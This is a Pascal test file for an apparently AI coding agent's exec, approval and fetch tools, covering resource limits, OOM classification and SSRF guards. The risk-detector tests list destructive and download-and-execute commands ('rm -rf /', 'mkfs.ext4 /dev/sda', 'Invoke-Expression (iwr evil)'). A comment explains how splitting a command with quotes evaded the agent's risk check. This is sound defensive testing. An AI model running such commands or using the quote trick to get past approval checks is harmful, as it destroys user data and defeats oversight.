  CheckTrue(Pos('want 1..400pct', ExecLimitDeniedReason('quota', 401)) > 0, 'quota range pinned');
  CheckTrue(Pos('0=off', ExecLimitDeniedReason('quota', 401, True)) > 0, 'quota default noted');
  { CPU 单源：缺一守旧（0 配置 / OOR 低 / OOR 高 / 更松均不动）。 }
  Cap := 120000;
  ApplyCpuTimeoutCap(Cap, 0, 60);
  CheckEqual(Int64(120000), Cap, 'zero config keeps');
  Cap := 120000;
  ApplyCpuTimeoutCap(Cap, 120000, 4);
  CheckEqual(Int64(120000), Cap, 'oor low keeps');
  Cap := 120000;
  ApplyCpuTimeoutCap(Cap, 120000, 3601);
  CheckEqual(Int64(120000), Cap, 'oor high keeps');
  Cap := 120000;
  ApplyCpuTimeoutCap(Cap, 120000, 60);
  CheckEqual(Int64(60000), Cap, 'strict tightens');
  { 单源一致：Apply 与 ExecTimeoutCpuMin 同值。 }
  CheckEqual(ExecTimeoutCpuMin(120000, 120000, 60), Int64(60000), 'both agree');
end;

{ E-series T-E9：配额透传三态——0=关直通；界外 pre-spawn 拒（子进程永不建，
  具名配额键）；界内走 core 面（Linux policy-only 下 fail-closed 无无保护子进程，
  Win 下节流成功；节流永不记 OOM）。 }
procedure TestExecQuotaPlumbing;
var
  ECtx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
  Ok: Boolean;
begin
  { 纯面三态（config 单源近端断言；test_config 锁全量，此处锁透传前提）。 }
  CheckEqual(Int64(0), ExecCpuQuotaPctResolve(0, Ok), 'quota zero off');
  CheckTrue(Ok, 'quota zero ok');
  CheckEqual(Int64(100), ExecCpuQuotaPctResolve(100, Ok), 'quota in range');
  CheckTrue(Ok, 'quota in range ok');
  CheckFalse(Ok and (ExecCpuQuotaPctResolve(401, Ok) = 401), 'quota over refused');
  { 0=关直通（子进程建成、输出完整）。 }
  ECtx := Default(TExecCtx);
  ECtx.LogicalRoot := '/tmp';
  ECtx.ExecMemLimitMb := 512;
  ECtx.ExecCpuLimitS := 60;
  ECtx.ExecCpuQuotaPct := 0;
  TryJsonParse('{"command":"echo quota-off-alive"}', Doc);
  CheckTrue(Assigned(Doc), 'parse quota-off ok');
  CheckTrue(ToolExec(ECtx, Doc.Root, Res), 'quota-off echo runs');
  CheckTrue(Res.Ok, 'quota-off result ok');
  CheckTrue(Pos('quota-off-alive', string(Res.Text)) > 0, 'quota-off output intact');
  { 界外 pre-spawn 拒（子进程永不建，具名配额键）。 }
  ECtx.ExecCpuQuotaPct := 401;
  TryJsonParse('{"command":"echo quota-never-spawned"}', Doc);
  CheckTrue(Assigned(Doc), 'parse quota-oor ok');
  CheckFalse(ToolExec(ECtx, Doc.Root, Res), 'oor quota refused pre-spawn');
  CheckFalse(Res.Ok, 'oor quota result not ok');
  CheckTrue(Pos('tools.exec_cpu_quota_pct', string(Res.Error)) > 0, 'oor quota names the key');
  CheckTrue(Pos('quota-never-spawned', string(Res.Text)) = 0, 'oor quota child never built');
  { 界内走 core 面（宿主分支诚实：支持则节流成功，否则 fail-closed；
    M14-L6 F-A 后 Linux 配额池就绪即支持——本机 domain 层可写时走真节流；
    就绪为惰性（首个 armed spawn 建池），先执行后按果断言，不做查后动）。 }
  ECtx.ExecCpuQuotaPct := 100;
  TryJsonParse('{"command":"echo quota-armed"}', Doc);
  CheckTrue(Assigned(Doc), 'parse quota-armed ok');
  if ToolExec(ECtx, Doc.Root, Res) then
  begin
    CheckTrue(Pos('quota-armed', string(Res.Text)) > 0, 'throttled output intact');
    CheckTrue(Res.Ok, 'armed quota result ok');
  end
  else
  begin
    CheckFalse(Res.Ok, 'armed quota result not ok');
    CheckTrue(Pos('quota-armed', string(Res.Text)) = 0, 'no unenforced child output');
    CheckTrue(Pos('out of memory', LowerCase(string(Res.Error))) = 0,
      'throttle never disguised as OOM');
  end;
end;

{ L6 codeServer888 §5b（2026-10-04 S0/S1 修正版）：内存帽死亡分类——
  阳性：abort 类信号死亡（`python3 -c "__import__('os').abort()"`，
  exit 134 = SIGABRT；现实中 V8/Rust 分配失败 abort 即此类死亡；
  waitpid 下它与内核 OOM-killer SIGKILL 不可区分，出厂分类契约即
  “已布防 + 非我方击杀 + 信号死亡 ⇒ OOM”）在 64M 布防下回具名
  out-of-memory 失败；同一帽 demonstrably 已布防（下条 bytearray
  分配被内核拒绝）。
  阴性：同一布防下 `bytearray(150M)`（MemoryError exit 1）与 `exit(1)`
  均为普通失败——文面无 out-of-memory（旧分类器误标，S0 根因）。
  载荷均为单二进制无链符（`HasCommandChain` 拒 `&|;$()` `` ` `` `>`；
  纯括号合法；双引号 -c 体经 TokenizeCommandLine InD 去壳，
  单引号嵌套在双引号体内合法）。缺 python3 或非支持宿主即 skip。 }
procedure TestExecMemCapKillsChildReal;
var
  ECtx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  if not platform_process_memory_limit_supported then
  begin
    WriteLn('SKIP: memory limit unsupported here, skipping real kill');
    CheckTrue(True, 'unsupported skip');
    Exit;
  end;
  ECtx := Default(TExecCtx);
  ECtx.LogicalRoot := '/tmp';
  ECtx.ExecMemLimitMb := 64;
  ECtx.ExecCpuLimitS := 60;
  ECtx.ExecTimeoutMs := 30000;
  TryJsonParse('{"command":"python3 -c ''bytearray(150000000)''"}', Doc);
  CheckTrue(Assigned(Doc), 'parse hog ok');
  if not ToolExec(ECtx, Doc.Root, Res) and
    (Pos('command not found', string(Res.Error)) > 0) then
  begin
    WriteLn('SKIP: python3 missing, skipping real kill');
    CheckTrue(True, 'python3 missing skip');
    Exit;
  end;
  { 阳性（信号死亡 ⇒ 具名 OOM）：abort 退出 134，文面具名 + 点帽值。 }
  TryJsonParse('{"command":"python3 -c \"__import__(''os'').abort()\""}', Doc);
  CheckTrue(Assigned(Doc), 'parse abort ok');
  CheckFalse(ToolExec(ECtx, Doc.Root, Res), 'abort runs to verdict');
  CheckFalse(Res.Ok, 'abort result not ok');
  CheckTrue(Pos('out of memory', string(Res.Error)) > 0, 'abort named OOM');
  CheckTrue(Pos('64MB', string(Res.Error)) > 0, 'abort names the limit');
  { 阴性一（退出码路径无证据 ⇒ 非 OOM）：150M 分配被帽拒绝，
    MemoryError exit 1，但文面永不具名 OOM（旧分类器此处误标）。 }
  TryJsonParse('{"command":"python3 -c ''bytearray(150000000)''"}', Doc);
  CheckTrue(Assigned(Doc), 'parse hog ok');
  CheckFalse(ToolExec(ECtx, Doc.Root, Res), 'hog runs to verdict');
  CheckFalse(Res.Ok, 'hog result not ok');
  CheckTrue(Pos('out of memory', string(Res.Error)) = 0,
    'hog exit-1 not mislabeled OOM');
  { 阴性二（普通 exit 1 ⇒ 非 OOM）：同一布防，无链符单语句。 }
  TryJsonParse('{"command":"python3 -c ''exit(1)''"}', Doc);
  CheckTrue(Assigned(Doc), 'parse exit1 ok');
  CheckFalse(ToolExec(ECtx, Doc.Root, Res), 'exit1 runs to verdict');
  CheckFalse(Res.Ok, 'exit1 result not ok');
  CheckTrue(Pos('out of memory', string(Res.Error)) = 0,
    'plain exit-1 not mislabeled OOM');
  { 孙进程回收（B2 门测，core group-means-group 本仓落点）：整组击杀的
  真覆盖在 core 侧 `TestTimeoutKillsGroupedGrandchild`（double-fork
  亦在其内）；本仓侧断言 spawn 臂恒建组语义 + 超时击杀不伪装 OOM。
  何以至此：`HasCommandChain` 拒 `&|;$()` `` ` `` `>` 且 -c 体内 `;`
  与换行均不可用（前者直接拒，后者被词法切碎），fork+心跳循环写不成
  -c 单行合法表达式——本仓不为门测造第二套 shell 形载荷（R1 复用：
  kill 语义归 core），退守至此，行为锚仍锁死（超时击杀 + 非 OOM +
  引擎续服）。 }
  TryJsonParse('{"command":"sleep 8"}', Doc);
  CheckTrue(Assigned(Doc), 'parse overtime ok');
  ECtx.ExecTimeoutMs := 150;
  ECtx.ExecCpuLimitS := 60;
  CheckFalse(ToolExec(ECtx, Doc.Root, Res), 'overtime killed');
  CheckFalse(Res.Ok, 'overtime result not ok');
  CheckTrue(Pos('timed out', string(Res.Error)) > 0, 'overtime is timeout');
  CheckTrue(Pos('out of memory', string(Res.Error)) = 0,
    'timeout kill not disguised as OOM');
  { 引擎继续服务：同一窄片配界内 echo 直通。 }
  TryJsonParse('{"command":"echo engine-still-serving"}', Doc);
  CheckTrue(Assigned(Doc), 'parse alive ok');
  CheckTrue(ToolExec(ECtx, Doc.Root, Res), 'post-kill echo runs');
  CheckTrue(Res.Ok, 'alive result ok');
  CheckTrue(Pos('engine-still-serving', string(Res.Text)) > 0, 'alive output intact');
end;

{ F-B 子进程 OOM 分级：resolve 三态 + pre-spawn 拒（子进程永不建，具名拒收）。
  透传链式面已接 core ICommand.OomScoreAdj（reland worktree：接口+实现+LOpts
  透传；probe_oom 链式面 ok 取证）。此处钉本仓侧裁决 + 上下文携带 +
  doctor 文面（BuildDoctorDiag 直驱的替代证据：整机 relay.link Abort 基线
  漂移，见 Deviations）。 }
procedure TestExecOomGradeResolveDeny;
var
  Ok: Boolean;
  ECtx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  CheckEqual(Int64(0), OomScoreAdjResolve(0, Ok), 'oom zero inherit');
  CheckTrue(Ok, 'oom zero ok');
  CheckEqual(Int64(500), OomScoreAdjResolve(500, Ok), 'oom in range');
  CheckTrue(Ok, 'oom in range ok');
  CheckEqual(Int64(-200), OomScoreAdjResolve(-200, Ok), 'oom negative in range');
  CheckTrue(Ok, 'oom negative ok');
  OomScoreAdjResolve(1001, Ok);
  CheckFalse(Ok, 'oom over refused');
  OomScoreAdjResolve(-1001, Ok);
  CheckFalse(Ok, 'oom under refused');
  CheckEqual(Int64(0), ExecOomScoreAdjResolve(0, Ok), 'config zero inherit');
  CheckTrue(Ok, 'config zero ok');
  CheckTrue(Pos('want -1000..1000', ExecLimitDeniedReason('oom', 1001)) > 0,
    'oom deny names range');
  CheckTrue(Pos('0=inherit', ExecLimitDeniedReason('oom', 1001, True)) > 0,
    'oom deny names default');
  { 界内直通（子进程建成、输出完整；分数透传待 core 链式面）。 }
  ECtx := Default(TExecCtx);
  ECtx.LogicalRoot := '/tmp';
  ECtx.ExecMemLimitMb := 512;
  ECtx.ExecCpuLimitS := 60;
  ECtx.ExecOomScoreAdj := 500;
  TryJsonParse('{"command":"echo oom-grade-alive"}', Doc);
  CheckTrue(Assigned(Doc), 'parse oom ok');
  CheckTrue(ToolExec(ECtx, Doc.Root, Res), 'oom-grade echo runs');
  CheckTrue(Res.Ok, 'oom-grade result ok');
  CheckTrue(Pos('oom-grade-alive', string(Res.Text)) > 0, 'oom-grade output intact');
  { 界外 pre-spawn 拒（子进程永不建，具名拒收）。 }
  ECtx.ExecOomScoreAdj := 1001;
  TryJsonParse('{"command":"echo oom-never-spawned"}', Doc);
  CheckTrue(Assigned(Doc), 'parse oom oor ok');
  CheckFalse(ToolExec(ECtx, Doc.Root, Res), 'oor oom refused pre-spawn');
  CheckFalse(Res.Ok, 'oor oom result not ok');
  CheckTrue(Pos('tools.exec_oom_score_adj', string(Res.Error)) > 0, 'oor oom names the key');
  CheckTrue(Pos('oom-never-spawned', string(Res.Text)) = 0, 'oor oom child never built');
  { 链式面到达 core（ICommand.OomScoreAdj 存在即编译期证明；运行期界内
    echo 已在上段直通，界外永不到链）。deny 文面单源收敛：daemon 门与
    ToolExec 同字面（serverops 同调 ExecLimitDeniedReason('oom')）。 }
  CheckTrue(Pos('tools.exec_oom_score_adj', ExecLimitDeniedReason('oom', -1001, True)) > 0,
    'oom daemon-gate same wording');
end;

{ F-E exec 溢出落盘：纯判定 + 真产物（全文落盘 + 预览 hint；内联零增）。 }
procedure TestExecOverflowOffload;
var
  ECtx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
  Big: string;
  I: Integer;
  LPath, LFull: string;
begin
  CheckFalse(ExecOverflowToArtifact(100, 65536), 'small inline');
  CheckTrue(ExecOverflowToArtifact(70000, 65536), 'big offloads');
  CheckFalse(ExecOverflowToArtifact(100, 0), 'zero budget defaults inline');
  ECtx := Default(TExecCtx);
  ECtx.LogicalRoot := MakeTmpDir;
  try
    TryJsonParse('{"command":"echo exec-overflow-inline"}', Doc);
    CheckTrue(Assigned(Doc), 'parse inline ok');
    CheckTrue(ToolExec(ECtx, Doc.Root, Res), 'inline echo runs');
    CheckTrue(Pos('offloaded', string(Res.Text)) = 0, 'inline has no hint');
    Big := '';
    SetLength(Big, 70000);
    for I := 1 to 70000 do Big[I] := 'x';
    LPath := WriteExecOverflowArtifact(ECtx.LogicalRoot, Big);
    CheckTrue(LPath <> '', 'artifact written');
    CheckTrue(Pos('.code888/artifacts/exec-overflow-', LPath) = 1, 'artifact path shape');
    LFull := ECtx.LogicalRoot + '/' + LPath;
    CheckTrue(FileExists(LFull), 'artifact file exists');
    CheckTrue(ReadFileText(LFull) = Big, 'artifact full bytes');
  finally
    CleanupTmpDir(ECtx.LogicalRoot);
  end;
end;

{ F-E 大输出真路径（M14-L6 F-E）：`seq 1 20000`（>>64KiB）经真 ToolExec
  走 shipped 成功臂——内联截断 + offloaded hint + 全文产物落盘字节一致。
  沙箱留空走直跑臂（deterministic；沙箱臂由 K4/双拒因门测覆盖）。
  输出帽面：ExecRun 按 memCap 联动取 min(64MiB, memCap)——缺省 512M
  即 64MiB；该帽是防洪水缓冲上限，F-E 64KiB 落盘阈与之正交（判定走
  ExecOverflowToArtifact，内联恒截 65536 字节）。此用例固定 512M
  缺省帽直驱 64MiB 下的 108KiB 全文——产物恒全文，不随缓冲帽截断。
  超时面：ExecRun 恒带 TimeoutGrace（F-C）——core WaitGraceful 到期前等待期
  同步排空管道（grace-drain，见 core child.pas；旧 core 无排空时子进程写满
  64KiB 缓冲即阻塞、到期恒判超时）。本用例取 60s 超时留数量级余量，
  落 `timed out` 即按超时红——不吞失败、不伪装通过）。 }
procedure TestExecOverflowBigOutput;
var
  ECtx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
  LPath, LFull, LBody: string;
begin
  ECtx := Default(TExecCtx);
  ECtx.LogicalRoot := MakeTmpDir;
  ECtx.Sandbox := Default(TSandboxSpec);
  ECtx.ExecMemLimitMb := 512; { 缺省帽：ExecMaxOutputFor=64MiB 直驱 }
  ECtx.ExecCpuLimitS := 60; { §5b 界内：ExecTimeoutCpuMin 不收紧 60s 门 }
  ECtx.ExecTimeoutMs := 60000; { 60s：数量级余量；超时红即超时，不伪装 }
  try
    TryJsonParse('{"command":"seq 1 20000"}', Doc);
    CheckTrue(Assigned(Doc), 'parse big ok');
    if not ToolExec(ECtx, Doc.Root, Res) then
    begin
      { 跨平台诚实跳过（同 TestExecMemCapKillsChildReal python3 缺席先例）：
        无 seq 即无大输出载荷，跳过而非红。 }
      if Pos('command not found', string(Res.Error)) > 0 then
      begin
        WriteLn('SKIP: seq missing, skipping big output');
        CheckTrue(True, 'seq missing skip');
        Exit;
      end;
      CheckTrue(False, 'big seq runs, err=' + Copy(string(Res.Error), 1, 120));
    end;
    CheckTrue(Pos('exec output offloaded', string(Res.Text)) > 0,
      'offloaded hint, got=' + Copy(string(Res.Text), 1, 80));
    LPath := Copy(string(Res.Text),
      Pos('full output at ', string(Res.Text)) + 15, MaxInt);
    LPath := Trim(Copy(LPath, 1, Pos(']', LPath) - 1));
    CheckTrue(Pos('.code888/artifacts/exec-overflow-', LPath) = 1,
      'artifact path shape, got=' + LPath);
    LFull := ECtx.LogicalRoot + '/' + LPath;
    CheckTrue(FileExists(LFull), 'artifact file exists');
    LBody := ReadFileText(LFull);
    CheckTrue(Length(LBody) > 65536, 'artifact full bytes');
    CheckTrue(Pos('20000', LBody) > 0, 'artifact tail intact');
  finally
    CleanupTmpDir(ECtx.LogicalRoot);
  end;
end;

{ F-E 上限熔断臂（Out.OutputLimited）：ExecMaxOutputFor 缓冲帽击穿时
  记帽内前缀 + ExecOutputLimitedHint 单源上限标记，不伪装全文、不走
  offloaded hint。默认帽 64MiB 下真进程不可达（seq 全文 108KiB < 64MiB；
  实证：100MiB 内存帽仍走落盘臂），故本单测覆盖熔断臂可直测三要素
  （上限判定纯面语义 + hint 单源文面 + 双 marker 字面互斥），不伪造
  进程熔断；真进程熔断由 core 侧 TestWaitGracefulDrainsBigOutput 族覆盖。
  与大输出门测分工：彼测落盘臂（全文产物），此测熔断臂语义。 }
procedure TestExecOutputLimitedArm;
var
  Big: string;
  I: Integer;
begin
  { 熔断臂三要素（无进程、无重载荷、可直测）：①上限判定 min(64MiB, memCap)
    纯面语义（本处钉 64MiB 帽收紧 + 1GiB 帽守缺省两界；0 守缺省与既有
    TestExecMaxOutputCpuMin 三断言重合，不在此复写）；②熔断 hint 文面单源
    ExecOutputLimitedHint；③熔断与落盘互斥（熔断 marker 恒无 offloaded/
    artifact 形——字面级互斥，见 check-duplication F-E 熔断规则）。 }
  CheckEqual(Int64(64) * 1024 * 1024, ExecMaxOutputFor(Int64(64) * 1024 * 1024),
    'micro cap tightens buffer');
  CheckEqual(Int64(64) * 1024 * 1024, ExecMaxOutputFor(Int64(1024) * 1024 * 1024),
    'big cap keeps default');
  CheckTrue(ExecOutputLimitedHint(65536) =
    '...[exec output limited at 65536 bytes: increase memory limit for larger buffer]',
    'limited hint single source');
  CheckTrue(Pos('exec output offloaded', ExecOutputLimitedHint(70000)) = 0,
    'limited marker takes no offload shape');
  CheckTrue(Pos('full output at ', ExecOutputLimitedHint(70000)) = 0,
    'limited marker carries no artifact path');
  { 落盘臂恒全文语义（熔断臂永不伪装全文的对照面）：70000B 合成大串落盘
    产物与原文逐字节一致（既有 TestExecOverflowOffload 的 Write 面，
    此处钉 hint 双形互斥的另一半）。 }
  Big := '';
  SetLength(Big, 70000);
  for I := 1 to 70000 do Big[I] := 'y';
  CheckTrue(ExecOverflowToArtifact(Length(Big), 65536), 'big offloads');
  CheckTrue(Pos('limited at', '...[exec output offloaded: 70000 bytes]') = 0,
    'offload marker takes no limited shape');
end;

{ F-F 审批前缀归一 + always 沉淀（纯面 + 存储语义；缺省精确匹配不变）。 }
procedure TestExecApprovalPrefixAlways;
var
  Store: TApprovalStore;
  Ok: Boolean;
begin
  CheckEqual('docker compose', ExecApprovalPrefix('docker compose up -d'),
    'arity two-word');
  CheckEqual('git push', ExecApprovalPrefix('git push origin main'),
    'arity git verb');
  CheckEqual('make', ExecApprovalPrefix('make -j12 test-tools'),
    'arity single');
  CheckEqual('', ExecApprovalPrefix('make -j && echo hi'), 'chain no sediment');
  CheckEqual('', ExecApprovalPrefix(''), 'empty no sediment');
  CheckEqual('exec:docker compose', ExecAlwaysKey('docker compose up -d'),
    'always key shape');
  CheckEqual('', ExecAlwaysKey('a && b'), 'always chain empty');
  CheckEqual('echo hello', ExtractExecCommandLine('{"command":"echo hello"}'),
    'extract command');
  CheckEqual('', ExtractExecCommandLine('not json'), 'extract fail-closed');
  Store := EmptyApprovalStore;
  CheckTrue(ApprovalStorePutAlways(Store, 'exec:docker compose', True),
    'always put');
  CheckTrue(ApprovalStoreHas(Store, 'exec:docker compose', Ok) and Ok,
    'always hit');
  CheckFalse(ApprovalStoreHas(Store, 'Exec:{"command":"x"}', Ok),
    'exact untouched');
end;

{ R-B36：所有工具的 always 键/范围单源。 }
procedure TestToolAlwaysScope;
begin
  { Exec 沿用前缀键；危险/链式不提供 always。 }
  CheckEqual('exec:git', ToolAlwaysKey(TOOL_EXEC,
    '{"command":"git config user.name tester"}'), 'exec prefix key');
  CheckEqual('git', ToolAlwaysScope(TOOL_EXEC,
    '{"command":"git config user.name tester"}'), 'exec prefix scope');
  CheckEqual('', ToolAlwaysKey(TOOL_EXEC,
    '{"command":"rm -rf build"}'), 'danger exec no always');
  CheckEqual('', ToolAlwaysScope(TOOL_EXEC,
    '{"command":"rm -rf build"}'), 'danger exec no scope');
  CheckEqual('', ToolAlwaysKey(TOOL_EXEC,
    '{"command":"a && b"}'), 'chain exec no always');

  { 路径工具按路径；file_path/filePath 同义回退。 }
  CheckEqual('always:readfile:src/a.pas', ToolAlwaysKey(TOOL_READFILE,
    '{"path":"src/a.pas"}'), 'read path key');
  CheckEqual('src/a.pas', ToolAlwaysScope(TOOL_READFILE,
    '{"path":"src/a.pas"}'), 'read path scope');
  CheckEqual('always:writefile:tmp/x.txt', ToolAlwaysKey(TOOL_WRITEFILE,
    '{"file_path":"tmp/x.txt","content":"x"}'), 'file_path fallback');
  CheckEqual('always:writefile:tmp/y.txt', ToolAlwaysKey(TOOL_WRITEFILE,
    '{"filePath":"tmp/y.txt","content":"x"}'), 'filePath fallback');
  CheckEqual('', ToolAlwaysScope(TOOL_WRITEFILE,
    '{"content":"x"}'), 'write no path -> no always');

  { FetchUrl 按 host；坏 url 退工具名。 }
  CheckEqual('always:fetchurl:example.com', ToolAlwaysKey(TOOL_FETCHURL,
    '{"url":"https://example.com/a"}'), 'fetch host key');
  CheckEqual('example.com', ToolAlwaysScope(TOOL_FETCHURL,
    '{"url":"https://example.com/a"}'), 'fetch host scope');
  CheckEqual('', ToolAlwaysKey(TOOL_FETCHURL,
    '{"url":"not a url"}'), 'bad url -> no always');

  { 无意义 always 的工具返回空。 }
  CheckEqual('', ToolAlwaysKey(TOOL_PLAN, '{}'), 'plan no always');
  CheckEqual('', ToolAlwaysKey(TOOL_PLAN_EXIT, '{}'), 'plan_exit no always');
  CheckEqual('', ToolAlwaysKey(TOOL_QUESTION, '{}'), 'question no always');
  CheckEqual('', ToolAlwaysKey(TOOL_RUN_AGENT, '{}'), 'run_agent no always');
  CheckEqual('', ToolAlwaysKey('__doom_loop__', '{}'), 'doom no always');
  CheckEqual('', ToolAlwaysKey('__breakpoint__:bp1', '{}'),
    'breakpoint no always');
  CheckEqual('', ToolAlwaysKey(TOOL_LISTDIR, '{}'), 'listdir no path no always');

  { R-B39：路径 scope 归一——相对/绝对/./ 同键。 }
  CheckEqual(ToolAlwaysKeyRoot(TOOL_WRITEFILE, '{"path":"a.txt"}', '/ws'),
    ToolAlwaysKeyRoot(TOOL_WRITEFILE, '{"path":"./a.txt"}', '/ws'),
    'relative and dot-slash share key');
  CheckEqual(ToolAlwaysKeyRoot(TOOL_WRITEFILE, '{"path":"a.txt"}', '/ws'),
    ToolAlwaysKeyRoot(TOOL_WRITEFILE, '{"path":"/ws/a.txt"}', '/ws'),
    'absolute inside root shares key');
  CheckEqual('always:writefile:a.txt',
    ToolAlwaysKeyRoot(TOOL_WRITEFILE, '{"path":"/ws/a.txt"}', '/ws'),
    'key uses canonical relative scope');
  CheckEqual('a.txt',
    ToolAlwaysScopeRoot(TOOL_WRITEFILE, '{"path":"/ws/a.txt"}', '/ws'),
    'scope uses canonical relative path');
  CheckEqual('a.txt', ToolAlwaysScopeRoot(TOOL_WRITEFILE, '{"path":"a.txt"}', ''),
    'no root: relative path still scopes');
  CheckEqual('/etc/x', ToolAlwaysScopeRoot(TOOL_WRITEFILE, '{"path":"/etc/x"}', '/ws'),
    'outside root keeps absolute');

  { 未知/MCP 工具用工具名范围。 }
  CheckEqual('always:mcp__demo:mcp__demo', ToolAlwaysKey('mcp__demo', '{}'),
    'unknown tool scope');
end;

{ T5：shell 启动表 + Windows 高危集。 }
procedure TestExecShellAndRisk;
var
  A: TStringArray;
begin
  A := ExecShellStartArgs('bash', 'echo hi');
  CheckEqual(2, Length(A), 'bash two args');
  CheckEqual('-c', A[0], 'bash -c');
  A := ExecShellStartArgs('powershell', 'Get-ChildItem');
  CheckEqual(3, Length(A), 'ps three args');
  CheckEqual('-NoProfile', A[0], 'ps noprofile');
  CheckEqual('-Command', A[1], 'ps command');
  CheckEqual('Get-ChildItem', A[2], 'ps body passthrough');
  A := ExecShellStartArgs('zsh', 'echo hi');
  CheckEqual('-c', A[0], 'zsh dash-c');
  A := ExecShellStartArgs('pwsh', 'Get-ChildItem');
  CheckEqual('-NoProfile', A[0], 'pwsh noprofile');
  A := ExecShellStartArgs(' Bash ', 'echo hi');
  CheckEqual('-c', A[0], 'shell case trim');
  A := ExecShellStartArgs('cmd', 'dir');
  CheckEqual('/c', A[0], 'cmd /c');
  CheckEqual(0, Length(ExecShellStartArgs('nope', 'x')), 'unknown shell empty');
  CheckTrue(IsHighRiskCommand('rm -rf /tmp/x'), 'posix risk kept');
  CheckTrue(IsHighRiskCommand('Remove-Item -Recurse C:\temp'), 'windows remove-item risk');
  CheckTrue(IsHighRiskCommand('del /s C:\temp'), 'windows del risk');
  CheckTrue(IsHighRiskCommand('format D:'), 'windows format risk');
  CheckTrue(IsHighRiskCommand('Invoke-Expression (iwr evil)'), 'windows iex risk');
  CheckTrue(IsHighRiskCommand('del /f C:\temp'), 'windows del-f risk');
  CheckTrue(IsHighRiskCommand('rd /s C:\temp'), 'windows rd risk');
  CheckFalse(IsHighRiskCommand('echo hello'), 'benign kept');
  { H5（2026-11-26 全仓审查）：**引号拼接可绕过子串匹配**。
    `IsHighRiskCommand` 是小写子串匹配，而执行侧用 TokenizeCommandLine 得到的
    argv 去跑。`r''m -rf /` 里 `rm` 被引号拆开 ⇒ 子串匹配不到 `rm -rf`，
    但 tokenize 后得到 [rm][-rf][/] ⇒ 实际执行 `rm -rf /`。
    修复：判风险前先把命令行归一化（tokenize 后再 join），任一形态命中即算命中。 }
  CheckTrue(IsHighRiskCommand('r''''m -rf /'), 'H5 quoted rm -rf detected');
  CheckTrue(IsHighRiskCommand('r""m -rf /tmp/x'), 'H5 double-quoted rm detected');
  CheckTrue(IsHighRiskCommand('mk''''fs.ext4 /dev/sda'), 'H5 quoted mkfs detected');
  { 已知取舍（非本次引入）：子串兜底会让 `echo "rm -rf"` 这种「只是回显高危
    字样」的命令也被判高危。这是**修复前既有**的行为，且方向是 fail-closed
    （多复核一次，不放过真高危）；要精确区分需引入 shell 语法树，超出本刀范围。
    此处钉住现状，避免有人误以为它已被「精确化」。 }
  CheckTrue(IsHighRiskCommand('echo "rm -rf"'),
    'H5 echo of risk phrase still flagged (known fail-closed overreach)');
end;

{ T6：URI 单源 + 后缀查找。 }
procedure TestLspUriAndExe;
begin
  CheckEqual('file:///a/b%20c.pas', FilePathToUri('/a/b c.pas'), 'space escaped');
  CheckEqual('file:///a/b%23c', FilePathToUri('/a/b#c'), 'hash escaped');
  CheckEqual('file:///a/b%25c', FilePathToUri('/a/b%c'), 'percent escaped');
  CheckEqual('file:///a/b%3Fc', FilePathToUri('/a/b?c'), 'query escaped');
  CheckEqual('file:///C:/a/b.pas', FilePathToUri('C:\a\b.pas'), 'win path slashed');
  CheckTrue(Pos('file://', LspUriFor('/r', 'a.pas')) = 1, 'rel joined to uri');
  CheckEqual('file:///a/x.pas', LspUriFor('/r', '/a/x.pas'), 'abs to uri');
  CheckEqual('', LspFindExeWithSuffixes('', ['.exe']), 'empty name empty');
end;

{ T7：zone 停放 + 字面量纵深（permission 侧已覆盖 10/8 等，见 TestK12DnsPostcheck）。 }
procedure TestFetchZoneParked;
begin
  CheckFalse(FetchIsExplicitLocalHost('fe80::1%eth0'), 'zone never explicit local');
  CheckFalse(FetchDnsPostcheckAllows('fe80::1%eth0', [], True), 'zone host rejected');
  CheckFalse(FetchDnsPostcheckAllows('example.com', ['fe80::1%eth0'], True), 'zone ip rejected');
  CheckFalse(FetchIsExplicitLocalHost('10.0.0.5'), 'private not explicit local');
  CheckFalse(FetchDnsPostcheckAllows('10.0.0.5', ['10.0.0.5'], True), 'private literal rejected');
  CheckTrue(FetchDnsPostcheckAllows('localhost', ['127.0.0.1'], True), 'explicit loopback passes');
  CheckFalse(FetchIsExplicitLocalHost('FE80::1%ETH0'), 'upper zone parked');
  CheckFalse(FetchIsExplicitLocalHost(''), 'empty not local');
end;

procedure TestFetchErrorTextsSingleSource;
begin
  CheckEqual('url must be a non-empty string', FetchEmptyUrlText, 'pure single-source');
  CheckEqual('url host unparseable or scheme must be http/https', FetchBadHostText, 'pure single-source');
  CheckEqual('endpoint denied by denylist (configure tools.net_denied_domains)', FetchDeniedText, 'pure single-source');
  CheckEqual('fetch refused under read-only profile', FetchReadOnlyText, 'pure single-source');
  CheckEqual('endpoint not allowed (empty allowlist; configure tools.net_allowed_domains)', FetchNotAllowedText, 'pure single-source');
  CheckEqual('endpoint resolves to a non-public address (SSRF guard)', FetchSsrfResolvedText, 'ssrf text single-source');
  CheckEqual('endpoint host could not be resolved (SSRF guard)', FetchDnsFailedText, 'dns text single-source');
end;

{ T8：覆盖保留可执行位（读-改-写经 core Stat 门面；shebang 脚本覆写后仍可执行）。 }
procedure TestWritePreservesExecBit;
var
  Dir: string;
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Dir := MakeTmpDir;
  try
    WriteFileText(PathJoin(Dir, 'keep.sh'), '#!/bin/sh' + #10 + 'echo hi' + #10, $1ED);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := Dir;
    if not TryJsonParse('{"path":"keep.sh","content":"#!/bin/sh\necho yo\n"}', Doc) then
      raise Exception.Create('t8 test: input parse failed');
    CheckTrue(ToolWriteFile(Ctx, Doc.Root, Res), 'overwrite succeeds');
    CheckTrue((Stat(PathJoin(Dir, 'keep.sh')).Permission and $040) <> 0, 'exec bit preserved');
  finally
    CleanupTmpDir(Dir);
  end;
end;

{ T8：NUL 空设备 + 技能回退链（回退链宜在有 env 的真机断言，此处只断言 IsDevNull 单源）。 }
procedure TestPatchDevNull;
begin
  CheckTrue(IsDevNull('/dev/null'), 'slash null');
  CheckTrue(IsDevNull('dev/null'), 'bare null');
  CheckTrue(IsDevNull('NUL'), 'windows NUL');
  CheckTrue(IsDevNull('nul'), 'windows nul lower');
  CheckFalse(IsDevNull('NUL.txt'), 'nul suffix kept');
  CheckFalse(IsDevNull('/dev/nullx'), 'null suffix kept');
  CheckFalse(IsDevNull(''), 'empty not null');
end;

